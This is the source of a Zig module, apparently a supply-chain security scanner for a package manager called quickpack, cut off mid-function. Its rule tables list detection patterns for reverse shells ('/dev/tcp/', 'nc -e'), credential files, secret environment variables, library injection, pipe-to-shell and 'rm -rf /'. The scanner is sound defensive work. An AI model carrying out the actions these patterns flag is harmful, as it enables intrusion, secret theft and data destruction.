//! Heuristic static supply-chain scanner for `quickpack` (`qpk scan`).
//!
//! Pattern and structural checks catch common obvious hazards before building, `dlopen`ing,
//! or running downloaded trees, but text-rule scanning is a heuristic only and cannot prove
//! safety against obfuscated or dynamic code (e.g. `importlib.import_module('sub'+'process')`).
//!
//! Recursively inspects `.quickpack/` (or any target directory/file) BEFORE building,
//! `dlopen`ing, or running any downloaded weights, kernels, backends, or scripts:
//! - Uses `lstat` / `fstatat(AT_SYMLINK_NOFOLLOW)` on top-level targets and every directory entry
//!   (never trusting `d_type` alone for `DT_UNKNOWN` / symlinks)
//! - Flags symlinks (`symlink-detected`) and special files (`unexpected-special-file`: FIFO,
//!   devices, sockets) without ever following or opening them
//! - Opens regular files with `O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC` and verifies `S_IFREG` via `fstat`
//! - Validates `.safetensors` and `.gguf` headers before skipping text scan (spoofed files emit
//!   HIGH `spoofed-weight-file` and are still fully text-scanned)
//! - Flags unsafe deserialization weight formats (`.pkl`, `.pickle`, `.pt`, `.pth`, `.ckpt`, `.joblib`)
//! - Flags unexpected Mach-O (32/64/Fat32/Fat64) / ELF / PE / ar / WebAssembly native binaries
//!   outside anchored store dirs. During post-build install scanning (`fetcher.scanPackage`), at
//!   most the single declared entrypoint shared library produced by an approved build (for any
//!   package kind: `backend`, `kernel`, `model`, `lib`) is exempted from `unexpected-native-binary`,
//!   and only after verifying it exists as a regular file whose header identifies a shared library
//!   for the install target OS (`MH_DYLIB` on macOS, `ET_DYN` with no `PT_INTERP` on Linux). Pre-build downloaded
//!   sources, `--no-build` installs, symlinks (`symlink-detected`), non-shared-library binaries
//!   (executables, `ar` archives, WebAssembly), missing declared outputs, and any additional native
//!   binary produced by the build's process group (which `tools.zig` tears down before `admitTree`
//!   and scanning) remain strictly blocked.
//! - Package mode (`ScanMode.package`) skips nothing. Project mode (`ScanMode.project`) skips only
//!   real root `.git` storage (`objects`, `logs`, `refs` under a `manifest.isGitMetadataSegment` dir)
//!   while text-scanning every hook and config (`hooks/*`, `config`, `config.worktree`,
//!   `modules/*/hooks/*`, `modules/*/config`, `worktrees/*/config`)
//! - Flags Unicode Trojan Source bidirectional control characters (U+061C, U+202A..U+202E, U+2066..U+2069)
//! - Reads every file to its end with the same text rules: network exfiltration, credential
//!   harvesting, persistence/privilege escalation, obfuscation, `DYLD_INSERT_LIBRARIES`, and unsafe
//!   subprocess/build execution. Nothing guesses whether a file is text or data. Not read are native
//!   binaries (refused or trusted, see above) and weights with a valid header. Two rules have a
//!   smaller scope: tokenizer files may hold bidirectional marks, and `.zig` has no eval/exec rule.
//! - A file with a NUL byte is read twice: each NUL as a space, and without the NULs. In such a file
//!   the two shortest rules (pipe-to-shell, bidirectional marks) count only with text around them,
//!   because their few bytes also occur by chance in data.
//! - A NUL byte alone never refuses a file. A HIGH pattern refuses it, except in a file that holds a
//!   NUL and has no script mark (script or source ending, `#!`, executable bit, Git hook): there the
//!   finding is MEDIUM with `warn` set, and the install prints it and goes on.
//! - Root-only `security.waive:` entries (`path`, `sha256`, `reason`) in `quickpack.yaml` apply
//!   only during `qpk publish` to content-pinned text-heuristic findings and are ignored in
//!   dependencies. They never waive symlinks, special files, unexpected native binaries, hidden
//!   bidirectional Unicode marks, unsafe or spoofed weights, or unreadable files.

const std = @import("std");
const fsopen = @import("fsopen");
const qsyaml = @import("qsyaml");
const declaration = @import("declaration.zig");
const manifest = @import("manifest.zig");
const binary_inspect = @import("binary_inspect.zig");

const Allocator = std.mem.Allocator;

pub const ScanMode = enum {
    /// Installed package tree: skips nothing.
    package,
    /// Project root: skips only real `.git` storage (`objects`, `logs`, `refs`) matched via
    /// `manifest.isGitMetadataSegment`, while text-scanning every hook and config.
    project,
};

pub const NativeTrust = struct {
    /// Exact real paths of verified wired store binaries (flat copies + their package sources).
    trusted_files: ?*const std.StringHashMapUnmanaged(void) = null,
    /// Real path of the project root when scanning in `.project` mode (trusts
    /// `<project_root>/zig-out/bin/*` and `<project_root>/zig-out/lib/*`).
    project_root: ?[]const u8 = null,
};

/// Real path of the scan target, looked up once. The walk opens every entry below it by name and
/// never follows a link, so the real path of an entry is this path plus the names walked.
/// A lookup per file is slow: for a relative path, macOS lists the parents of the current folder
/// each time (up to 38 ms per file).
const RealRoot = struct {
    /// Null when the target cannot be resolved: then no native binary is trusted.
    real: ?[]const u8,
    /// Length of the target in the paths that the walk reports.
    display_len: usize,

    fn pathAlloc(self: RealRoot, a: Allocator, display_path: []const u8) Allocator.Error!?[]u8 {
        const real = self.real orelse return null;
        const below = display_path[self.display_len..];
        const base = if (below.len > 0 and below[0] == '/') std.mem.trimEnd(u8, real, "/") else real;
        return try std.mem.concat(a, u8, &.{ base, below });
    }
};

pub const ScanError = error{
    TargetNotFound,
    UnreadableTarget,
    OutOfMemory,
};

pub const Severity = enum {
    high,
    medium,

    pub fn label(self: Severity) []const u8 {
        return switch (self) {
            .high => "HIGH",
            .medium => "MED",
        };
    }
};

pub const Finding = struct {
    severity: Severity,
    path: []u8,
    line: usize, // 0 for file-level findings
    rule: []const u8,
    detail: []u8,
    /// True ONLY for line-level text-heuristic rules (`scanLine` / `scanBuildScriptLine`).
    /// Structural, binary, symlink, special-file, bidi, NUL, unsafe/spoofed-weight,
    /// unreadable, oversized, and depth findings always stay `false` and cannot be waived.
    waivable: bool = false,
    /// Does not refuse the package, but an install prints it (`WarningPrinter`).
    warn: bool = false,
    /// A short match without text around it. It is dropped when the file turns out to hold a NUL.
    bare: bool = false,

    pub fn deinit(self: *Finding, a: Allocator) void {
        a.free(self.path);
        a.free(self.detail);
    }
};

pub const SecurityWaiver = @import("security_policy.zig").SecurityWaiver;
pub const SecurityPolicy = @import("security_policy.zig").SecurityPolicy;

pub const ScanReport = struct {
    allocator: Allocator,
    files_scanned: usize = 0,
    bytes_scanned: u64 = 0,
    high_count: usize = 0,
    medium_count: usize = 0,
    findings: std.ArrayListUnmanaged(Finding) = .empty,

    pub fn init(allocator: Allocator) ScanReport {
        return .{ .allocator = allocator };
    }

    pub fn deinit(self: *ScanReport) void {
        for (self.findings.items) |*f| f.deinit(self.allocator);
        self.findings.deinit(self.allocator);
    }

    fn addFindingWithKind(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
        waivable: bool,
    ) !void {
        const p_dup = try self.allocator.dupe(u8, path);
        errdefer self.allocator.free(p_dup);
        const d_dup = try self.allocator.dupe(u8, detail);
        errdefer self.allocator.free(d_dup);
        try self.findings.append(self.allocator, .{
            .severity = severity,
            .path = p_dup,
            .line = line,
            .rule = rule,
            .detail = d_dup,
            .waivable = waivable,
        });
        switch (severity) {
            .high => self.high_count += 1,
            .medium => self.medium_count += 1,
        }
    }

    pub fn addFinding(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
    ) !void {
        try self.addFindingWithKind(severity, path, line, rule, detail, false);
    }

    /// A MEDIUM finding that an install prints.
    fn addWarning(self: *ScanReport, path: []const u8, rule: []const u8, detail: []const u8) !void {
        try self.addFinding(.medium, path, 0, rule, detail);
        self.findings.items[self.findings.items.len - 1].warn = true;
    }
};

/// Prints the `warn` findings of the scans of one package, each of them once: a package is scanned
/// again after a patch, an adapter and a build.
pub const WarningPrinter = struct {
    allocator: Allocator,
    shown: std.StringHashMapUnmanaged(void) = .empty,

    pub fn deinit(self: *WarningPrinter) void {
        var it = self.shown.keyIterator();
        while (it.next()) |k| self.allocator.free(k.*);
        self.shown.deinit(self.allocator);
    }

    /// Returns the number of findings printed.
    pub fn print(self: *WarningPrinter, report: *const ScanReport, package: []const u8) Allocator.Error!usize {
        var printed: usize = 0;
        for (report.findings.items) |f| {
            if (!f.warn) continue;
            const key = try std.fmt.allocPrint(self.allocator, "{s}:{d}:{s}", .{ f.path, f.line, f.rule });
            errdefer self.allocator.free(key);
            const slot = try self.shown.getOrPut(self.allocator, key);
            if (slot.found_existing) {
                self.allocator.free(key);
                continue;
            }
            printed += 1;
            if (f.line > 0) {
                std.debug.print("qpk: [WARN] {s}:{d} ({s}): {s}\n", .{ f.path, f.line, f.rule, f.detail });
            } else {
                std.debug.print("qpk: [WARN] {s} ({s}): {s}\n", .{ f.path, f.rule, f.detail });
            }
        }
        if (printed > 0) {
            std.debug.print("qpk: security scan of '{s}': {d} warning(s), not refused\n", .{ package, printed });
        }
        return printed;
    }
};

const PatternRule = struct {
    needle: []const u8,
    severity: Severity,
    rule: []const u8,
    require_word_start: bool = false,
    require_word_end: bool = false,
    ignore_case: bool = true,
};

const TEXT_RULES = [_]PatternRule{
    // Network exfiltration / reverse shells (pipe-to-shell handled by `pipeToShellEnd`)
    .{ .needle = "/dev/tcp/", .severity = .high, .rule = "reverse-shell" },
    .{ .needle = "nc -e", .severity = .high, .rule = "reverse-shell", .require_word_start = true },
    .{ .needle = "curl ", .severity = .medium, .rule = "network-tool", .require_word_start = true },
    .{ .needle = "wget ", .severity = .medium, .rule = "network-tool", .require_word_start = true },
    // Credential & secret harvesting
    .{ .needle = ".ssh/id_", .severity = .high, .rule = "credential-access" },
    .{ .needle = ".aws/credentials", .severity = .high, .rule = "credential-access" },
    .{ .needle = "AWS_SECRET_ACCESS_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "OPENAI_API_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "ANTHROPIC_API_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = declaration.GITHUB_TOKEN_VAR, .severity = .medium, .rule = "secret-env" },
    .{ .needle = declaration.HF_TOKEN_VAR, .severity = .medium, .rule = "secret-env" },
    .{ .needle = "find-generic-password", .severity = .high, .rule = "keychain-access" },
    // Persistence & library injection
    .{ .needle = "DYLD_INSERT_LIBRARIES", .severity = .high, .rule = "dylib-injection" },
    .{ .needle = "LD_PRELOAD", .severity = .high, .rule = "so-injection" },
    .{ .needle = "launchctl load", .severity = .high, .rule = "persistence" },
    .{ .needle = "crontab ", .severity = .high, .rule = "persistence", .require_word_start = true },
    .{ .needle = "sudo ", .severity = .high, .rule = "priv-escalation", .require_word_start = true },
    .{ .needle = "rm -rf /", .severity = .high, .rule = "destructive-rm" },
    // Obfuscation / unsafe dynamic execution (`trust_remote_code = true` handled by `trustRemoteCodeAt`)
    .{ .needle = "base64 -d", .severity = .high, .rule = "obfuscated-payload" },
    .{ .needle = "base64 --decode", .severity = .high, .rule = "obfuscated-payload" },
    .{ .needle = "pickle.loads", .severity = .high, .rule = "unsafe-pickle" },
    .{ .needle = "torch.load(", .severity = .high, .rule = "unsafe-torch-load" },
    .{ .needle = "os.system(", .severity = .medium, .rule = "shell-exec" },
    .{ .needle = "subprocess.Popen", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.run", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.call", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "addSystemCommand", .severity = .medium, .rule = "build-exec", .require_word_start = true, .require_word_end = true },
    .{ .needle = "std.process.Child", .severity = .medium, .rule = "process-spawn", .require_word_start = true, .require_word_end = true },
};

// Dynamic source evaluation builtins. Zig has no runtime `eval`/`exec`, so only these rules are
// skipped for `.zig` sources (where `fn eval(` and `p.eval()` are ordinary identifiers).
const DYNAMIC_CODE_RULES = [_]PatternRule{
    .{ .needle = "eval(", .severity = .medium, .rule = "dynamic-eval", .require_word_start = true },
    .{ .needle = "exec(", .severity = .medium, .rule = "dynamic-exec", .require_word_start = true },
};

const UNSAFE_WEIGHT_EXTS = [_][]const u8{
    ".pkl",
    ".pickle",
    ".pt",
    ".pth",
    ".ckpt",
    ".joblib",
};

const KNOWN_TEXT_EXTS = [_][]const u8{
    ".sh",
    ".bash",
    ".zsh",
    ".py",
    ".js",
    ".ts",
    ".mjs",
    ".cjs",
    ".rb",
    ".pl",
    ".zig",
    ".zon",
    ".rs",
    ".c",
    ".h",
    ".cpp",
    ".cc",
    ".cxx",
    ".hpp",
    ".hh",
    ".hxx",
    ".m",
    ".mm",
    ".swift",
    ".metal",
    ".cmake",
    ".mk",
    ".toml",
    ".json",
    ".yaml",
    ".yml",
    ".patch",
    ".diff",
    ".md",
    ".txt",
};

const MAX_TEXT_SCAN_BYTES: u64 = 2 * 1024 * 1024; // 2 MiB threshold before emitting oversized-text-file
const MAX_SAFETENSORS_HDR_BYTES: u64 = 128 * 1024 * 1024; // 128 MiB max valid safetensors JSON header
const MIN_CHUNK_SIZE: usize = 4 * 1024;
const CHUNK_SIZE: usize = 256 * 1024;
/// Where a line is longer than the buffer, the next block repeats its last `CUT_OVERLAP` bytes.
/// Matches that start in the last `CUT_MARGIN` bytes of a block are left to the next one, so every
/// match is judged once, with `CUT_MARGIN` bytes on both sides.
const CUT_OVERLAP: usize = 1024;
const CUT_MARGIN: usize = CUT_OVERLAP / 2;
const MAX_SCAN_DEPTH: usize = 64;

fn isUnsafeWeightExt(path: []const u8) bool {
    for (UNSAFE_WEIGHT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn pathBasename(path: []const u8) []const u8 {
    return if (std.mem.lastIndexOfScalar(u8, path, '/')) |i| path[i + 1 ..] else path;
}

fn isCargoBuildScript(path: []const u8) bool {
    return std.ascii.eqlIgnoreCase(pathBasename(path), "build.rs");
}

fn isZigSource(path: []const u8) bool {
    return std.ascii.endsWithIgnoreCase(path, ".zig");
}

fn isCMakeFile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "CMakeLists.txt") or std.ascii.endsWithIgnoreCase(base, ".cmake");
}

fn isMakefile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "Makefile") or
        std.ascii.eqlIgnoreCase(base, "GNUmakefile") or
        std.ascii.endsWithIgnoreCase(base, ".mk");
}

fn isKnownTextExt(path: []const u8) bool {
    if (isMakefile(path) or isCMakeFile(path)) return true;
    for (KNOWN_TEXT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn isGitHookOrConfigSubpath(segs: []const []const u8) bool {
    if (segs.len == 0) return false;
    if (segs.len == 1) {
        return std.ascii.eqlIgnoreCase(segs[0], "config") or
            std.ascii.eqlIgnoreCase(segs[0], "config.worktree");
    }
    if (std.ascii.eqlIgnoreCase(segs[0], "hooks")) return true;
    if (std.ascii.eqlIgnoreCase(segs[0], "modules") or
        std.ascii.eqlIgnoreCase(segs[0], "worktrees"))
    {
        var i: usize = 1;
        while (i + 1 < segs.len) : (i += 1) {
            if (isGitHookOrConfigSubpath(segs[i + 1 ..])) return true;
        }
        return false;
    }
    return false;
}

fn isGitHookOrConfig(path: []const u8) bool {
    var seg_buf: [MAX_SCAN_DEPTH + 16][]const u8 = undefined;
    var count: usize = 0;
    var it = std.mem.tokenizeScalar(u8, path, '/');
    while (it.next()) |seg| {
        if (count >= seg_buf.len) break;
        seg_buf[count] = seg;
        count += 1;
    }
    const segs = seg_buf[0..count];
    for (segs, 0..) |seg, idx| {
        if (manifest.isGitMetadataSegment(seg)) {
            if (isGitHookOrConfigSubpath(segs[idx + 1 ..])) return true;
        }
    }
    return false;
}

fn hasDotDotSegment(path: []const u8) bool {
    var it = std.mem.splitScalar(u8, path, '/');
    while (it.next()) |seg| {
        if (std.mem.eql(u8, seg, "..")) return true;
    }
    return false;
}

/// True only when `file_real` is inside `<project_root>/zig-out/bin/` or `<project_root>/zig-out/lib/`.
fn isProjectBuildOutput(project_root: []const u8, file_real: []const u8) bool {
    if (project_root.len == 0 or file_real.len == 0) return false;
    if (hasDotDotSegment(file_real)) return false;
    const base = trimTrailingSlashes(project_root);
    const sub_rel = if (std.mem.eql(u8, base, "/")) blk: {
        if (file_real[0] != '/') return false;
        break :blk file_real[1..];
    } else blk: {
        if (file_real.len <= base.len + 1) return false;
        if (!std.mem.startsWith(u8, file_real, base) or file_real[base.len] != '/') return false;
        break :blk file_real[base.len + 1 ..];
    };
    return (std.mem.startsWith(u8, sub_rel, "zig-out/bin/") and sub_rel.len > "zig-out/bin/".len) or
        (std.mem.startsWith(u8, sub_rel, "zig-out/lib/") and sub_rel.len > "zig-out/lib/".len);
}

/// Native-binary trust comes only from a verified store wiring map or (in `.project` mode)
/// the project's own `<project_root>/zig-out/{bin,lib}/` build outputs.
pub fn isTrustedNativeBinary(mode: ScanMode, trust: NativeTrust, file_real: []const u8) bool {
    if (trust.trusted_files) |tf| {
        if (tf.contains(file_real)) return true;
    }
    if (mode == .project) {
        if (trust.project_root) |pr| {
            if (isProjectBuildOutput(pr, file_real)) return true;
        }
    }
    return false;
}

const MACHO_MAX_FAT_ARCHS = binary_inspect.MAX_FAT_ARCHES;
const ELF_MAX_PHNUM: u16 = 128;

pub const SharedLibFormat = manifest.SharedLibFormat;

/// Validates that `bytes` holds a genuine shared library for `format` (#1315) using the
/// single-owner Mach-O/Fat/ELF header walkers in `binary_inspect.zig`:
/// - `.macho`: thin Mach-O `MH_DYLIB` (32/64-bit) or universal Fat32/Fat64 where every arch slice
///   is an in-bounds `MH_DYLIB`.
/// - `.elf`: ELF32/ELF64 `ET_DYN` with no `PT_INTERP` program header (rejecting both `ET_EXEC`
///   and PIE `ET_DYN` executables).
pub fn isValidSharedLibraryBytes(bytes: []const u8, format: SharedLibFormat) bool {
    return switch (format) {
        .macho => binary_inspect.isValidMachoSharedLib(bytes, MACHO_MAX_FAT_ARCHS),
        .elf => binary_inspect.isValidElfSharedLib(bytes, ELF_MAX_PHNUM),
    };
}

/// Validate a GGUF file header: 4-byte magic `"GGUF"` and little-endian `u32` version `2` or `3`.
pub fn isValidGgufHeader(header: []const u8) bool {
    if (header.len < 8) return false;
    if (!std.mem.eql(u8, header[0..4], "GGUF")) return false;
    const version = std.mem.readInt(u32, header[4..8], .little);
    return version == 2 or version == 3;
}

/// Validate a safetensors file header: 8-byte little-endian `u64` header length `hdr_len`
/// with `2 <= hdr_len <= 128 MiB`, `8 + hdr_len <= file_size`, and leading JSON `'{'`.
pub fn isValidSafetensorsHeader(header: []const u8, file_size: u64) bool {
    if (header.len < 9 or file_size < 10) return false;
    const hdr_len = std.mem.readInt(u64, header[0..8], .little);
    if (hdr_len < 2 or hdr_len > MAX_SAFETENSORS_HDR_BYTES) return false;
    if (hdr_len > file_size - 8) return false;
    return header[8] == '{';
}

/// Detect UTF-8 encoded Unicode Trojan Source bidirectional control characters:
/// - U+061C (Arabic Letter Mark) = D8 9C
/// - U+202A..U+202E (LRE/RLE/PDF/LRO/RLO) = E2 80 AA..AE
/// - U+2066..U+2069 (LRI/RLI/FSI/PDI) = E2 81 A6..A9
pub fn hasBidiTrojanControl(bytes: []const u8) bool {
    return nextBidi(bytes, 0) != null;
}

const VEC = 64;
const Vec = @Vector(VEC, u8);

fn anyByte(v: Vec, byte: u8) bool {
    return @reduce(.Or, v == @as(Vec, @splat(byte)));
}

/// First bidirectional control character that starts at or after `start`.
fn nextBidi(bytes: []const u8, start: usize) ?usize {
    var i = start;
    while (i < bytes.len) {
        if (i + VEC <= bytes.len) {
            const v: Vec = bytes[i..][0..VEC].*;
            if (!anyByte(v, 0xD8) and !anyByte(v, 0xE2)) {
                i += VEC;
                continue;
            }
        }
        const end = @min(i + VEC, bytes.len);
        while (i < end) : (i += 1) {
            if (bidiLen(bytes[i..]) > 0) return i;
        }
    }
    return null;
}

fn bidiLen(b: []const u8) usize {
    if (b.len >= 2 and b[0] == 0xD8 and b[1] == 0x9C) return 2;
    if (b.len >= 3 and b[0] == 0xE2) {
        if (b[1] == 0x80 and b[2] >= 0xAA and b[2] <= 0xAE) return 3;
        if (b[1] == 0x81 and b[2] >= 0xA6 and b[2] <= 0xA9) return 3;
    }
    return 0;
}

/// Length of the character at the start of `b` when it is text: valid UTF-8, and no control
/// character but tab and line break. Otherwise 0.
fn textCharLen(b: []const u8) usize {
    const n: usize = switch (b[0]) {
        '\t', '\r', '\n', 0x20...0x7e => return 1,
        0xC2...0xDF => 2,
        0xE0...0xEF => 3,
        0xF0...0xF4 => 4,
        else => return 0,
    };
    return if (n <= b.len and std.unicode.utf8ValidateSlice(b[0..n])) n else 0;
}

/// Length of the text character that ends right before `end`, or 0.
fn textCharLenBefore(b: []const u8, end: usize) usize {
    for (1..@min(end, 4) + 1) |n| {
        if (textCharLen(b[end - n .. end]) == n) return n;
    }
    return 0;
}

fn isBlank(c: u8) bool {
    return c == ' ' or c == '\t' or c == '\r' or c == '\n';
}

const NEAR_BYTES = 64;

/// A space or line break at most `NEAR_BYTES` before `at`, with only text in between.
fn blankBefore(b: []const u8, at: usize) bool {
    var k = at;
    while (k > 0 and at - k < NEAR_BYTES) {
        if (isBlank(b[k - 1])) return true;
        const n = textCharLenBefore(b, k);
        if (n == 0) return false;
        k -= n;
    }
    return k == 0;
}

fn blankAfter(b: []const u8, at: usize) bool {
    var k = at;
    while (k < b.len and k - at < NEAR_BYTES) {
        if (isBlank(b[k])) return true;
        const n = textCharLen(b[k..]);
        if (n == 0) return false;
        k += n;
    }
    return k == b.len;
}

/// In a file with a NUL, a bidirectional mark counts only inside `MIN_BIDI_TEXT` bytes of text that
/// hold a space or line break near it. In 229 MB of real binary files a rule without this matched
/// 8895 times, and with it never.
const MIN_BIDI_TEXT = 24;

fn bidiInText(b: []const u8, at: usize) bool {
    const after = at + bidiLen(b[at..]);
    var lo = at;
    while (lo > 0 and at - lo < MIN_BIDI_TEXT) {
        const n = textCharLenBefore(b, lo);
        if (n == 0) break;
        lo -= n;
    }
    var hi = after;
    while (hi < b.len and hi - after < MIN_BIDI_TEXT) {
        const n = textCharLen(b[hi..]);
        if (n == 0) break;
        hi += n;
    }
    return hi - lo >= MIN_BIDI_TEXT and (blankBefore(b, at) or blankAfter(b, after));
}

fn isIdentChar(c: u8) bool {
    return std.ascii.isAlphanumeric(c) or c == '_';
}

fn startsWithIgnoreCase(haystack: []const u8, needle: []const u8) bool {
    if (haystack.len < needle.len) return false;
    return std.ascii.eqlIgnoreCase(haystack[0..needle.len], needle);
}

fn indexOfPosIgnoreCase(haystack: []const u8, start_index: usize, needle: []const u8) ?usize {
    if (needle.len == 0) return start_index;
    if (start_index + needle.len > haystack.len) return null;
    const first_lo = std.ascii.toLower(needle[0]);
    var i = start_index;
    const limit = haystack.len - needle.len;
    while (i <= limit) : (i += 1) {
        if (std.ascii.toLower(haystack[i]) == first_lo and
            std.ascii.eqlIgnoreCase(haystack[i .. i + needle.len], needle))
        {
            return i;
        }
    }
    return null;
}

/// Detect shell-pipe execution such as `| sh`, `|sh`, `| /bin/sh`, `| bash`, `| zsh`,
/// `| /usr/bin/env bash` while ignoring logical OR `||` and identifier prefixes like `| shift`.
/// Takes the position of the bar and returns the end of the shell name.
fn pipeToShellEnd(line: []const u8, bar: usize) ?usize {
    if (bar > 0 and line[bar - 1] == '|') return null;
    if (bar + 1 < line.len and line[bar + 1] == '|') return null;

    var j = bar + 1;
    while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
    if (j >= line.len) return null;

    var rem = line[j..];
    for ([_][]const u8{ "/usr/local/bin/", "/usr/bin/", "/bin/" }) |dir| {
        if (startsWithIgnoreCase(rem, dir)) {
            rem = rem[dir.len..];
            break;
        }
    }

    if (startsWithIgnoreCase(rem, "env") and rem.len > 3 and (rem[3] == ' ' or rem[3] == '\t')) {
        var k: usize = 3;
        while (k < rem.len and (rem[k] == ' ' or rem[k] == '\t')) : (k += 1) {}
        rem = rem[k..];
    }

    for ([_][]const u8{ "bash", "zsh", "sh" }) |sh| {
        if (!startsWithIgnoreCase(rem, sh)) continue;
        const end = line.len - rem.len + sh.len;
        if (rem.len == sh.len) return end;
        const next = rem[sh.len];
        if (isIdentChar(next) or next == ',' or next == '.' or next == ':' or next == '[' or next == '(' or next == '=') continue;
        // Ignore Zig payload captures like `for (shapes) |sh| {` where `|sh|` has no piped command.
        if (next == '|') {
            const after_bar = rem[sh.len + 1 ..];
            if (after_bar.len == 0 or after_bar[0] == ' ' or after_bar[0] == '\t' or after_bar[0] == '{' or after_bar[0] == '\r') {
                continue;
            }
        }
        return end;
    }
    return null;
}

/// In a file with a NUL, a pipe to a shell counts only as part of a command: a space or the start of
/// the line before the bar, only text in between, and the end of a command after the shell name.
/// The distance to the space has no limit.
const PipeGuard = struct {
    /// Position after the last bar looked at, and its answer. The next walk stops there, so a line
    /// full of bars is still read only once.
    known_to: usize = 0,
    blank: bool = true,

    fn inText(self: *PipeGuard, raw_line: []const u8, bar: usize, end: usize) bool {
        var k = bar;
        const blank = while (k > self.known_to) {
            if (isBlank(raw_line[k - 1])) break true;
            const n = textCharLenBefore(raw_line, k);
            if (n == 0) break false;
            k -= n;
        } else self.blank;
        self.* = .{ .known_to = bar + 1, .blank = blank };
        return blank and (end == raw_line.len or std.mem.indexOfScalar(u8, " \t\r;&|)<>\"'`}\\$\x00", raw_line[end]) != null);
    }
};

/// Detect `trust_remote_code=True` (with optional spaces around `=`, case-insensitive).
fn trustRemoteCodeAt(line: []const u8, from: usize, to: usize) ?usize {
    const key = TRUST_REMOTE_CODE;
    var pos: usize = from;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        if (idx >= to) return null;
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '=') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (startsWithIgnoreCase(line[j..], "true")) {
                const after = j + 4;
                if (after >= line.len or !isIdentChar(line[after])) return idx;
            }
        }
        pos = idx + 1;
    }
    return null;
}

fn ruleMatchesLine(line: []const u8, rule: PatternRule) bool {
    return ruleMatchAt(line, rule, 0, line.len) != null;
}

/// First match of `rule` that starts in `[from, to)`.
fn ruleMatchAt(line: []const u8, rule: PatternRule, from: usize, to: usize) ?usize {
    var pos: usize = from;
    while (if (rule.ignore_case)
        indexOfPosIgnoreCase(line, pos, rule.needle)
    else
        std.mem.indexOfPos(u8, line, pos, rule.needle)) |idx|
    {
        if (idx >= to) return null;
        const end = idx + rule.needle.len;
        const ok_start = !rule.require_word_start or (idx == 0 or !isIdentChar(line[idx - 1]));
        const ok_end = !rule.require_word_end or (end >= line.len or !isIdentChar(line[end]));
        if (ok_start and ok_end) return idx;
        pos = idx + 1;
    }
    return null;
}

const TRUST_REMOTE_CODE = "trust_remote_code";

/// Search for the lines that can match a rule of `scanLine`, many times faster than the rules
/// themselves. It may name a line that no rule matches, but never leaves out one that does: every
/// needle has at least 5 bytes, so one of its first four byte pairs starts at a multiple of 4.
const SUSPECT_STRIDE = 4;
const SuspectNeedle = struct { needle: []const u8 = "", offset: usize = 0 };
const SuspectTable = struct {
    /// Row in `needles` for a byte pair, folded with `| 0x20`; 0 for a pair that starts no needle.
    row: [1 << 16]u8,
    needles: [160][6]SuspectNeedle,
};

fn foldedPair(a: u8, b: u8) u16 {
    return @as(u16, a | 0x20) | (@as(u16, b | 0x20) << 8);
}

const SUSPECTS: SuspectTable = blk: {
    @setEvalBranchQuota(20_000);
    var t: SuspectTable = .{ .row = @splat(0), .needles = @splat(@splat(.{})) };
    var used: u8 = 0;
    for (TEXT_RULES ++ DYNAMIC_CODE_RULES ++ [_]PatternRule{.{ .needle = TRUST_REMOTE_CODE, .severity = .high, .rule = "" }}) |rule| {
        if (rule.needle.len <= SUSPECT_STRIDE) @compileError("needle too short for the search: " ++ rule.needle);
        for (0..SUSPECT_STRIDE) |offset| {
            const pair = foldedPair(rule.needle[offset], rule.needle[offset + 1]);
            if (t.row[pair] == 0) {
                used += 1;
                t.row[pair] = used;
            }
            const row = &t.needles[t.row[pair]];
            var k: usize = 0;
            while (row[k].needle.len > 0) k += 1;
            row[k] = .{ .needle = rule.needle, .offset = offset };
        }
    }
    break :blk t;
};

/// First place at or after `start` where a rule of `scanLine` can match, or an earlier place in the
/// same line.
fn nextSuspect(b: []const u8, start: usize) ?usize {
    var i = start - start % SUSPECT_STRIDE;
    while (i + VEC < b.len) : (i += VEC) {
        const v: Vec = b[i..][0..VEC].*;
        const folded: [VEC]u8 = v | @as(Vec, @splat(0x20));
        var hit: u8 = 0;
        comptime var k = 0;
        inline while (k < VEC) : (k += SUSPECT_STRIDE) hit |= SUSPECTS.row[std.mem.readInt(u16, folded[k..][0..2], .little)];
        if (hit == 0 and !anyByte(v, '|')) continue;
        if (firstSuspectIn(b, i, i + VEC, start)) |p| return p;
    }
    return firstSuspectIn(b, i, b.len, start);
}

fn firstSuspectIn(b: []const u8, lo: usize, hi: usize, start: usize) ?usize {
    var first: ?usize = null;
    for (lo..hi) |i| {
        if (b[i] == '|' and i >= start and pipeToShellEnd(b, i) != null) first = @min(first orelse i, i);
        if (i % SUSPECT_STRIDE != 0 or i + 1 == b.len) continue;
        const row = SUSPECTS.row[foldedPair(b[i], b[i + 1])];
        if (row == 0) continue;
        for (&SUSPECTS.needles[row]) |*s| {
            if (s.needle.len == 0) break;
            if (i < start + s.offset) continue;
            const at = i - s.offset;
            if (startsWithIgnoreCase(b[at..], s.needle)) first = @min(first orelse at, at);
        }
    }
    return first;
}

/// Detect suspicious `Command::new(...)` shell/network invocations inside Cargo `build.rs`.
fn matchesCargoHostileCommand(line: []const u8) bool {
    const key = "Command::new";
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '(') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
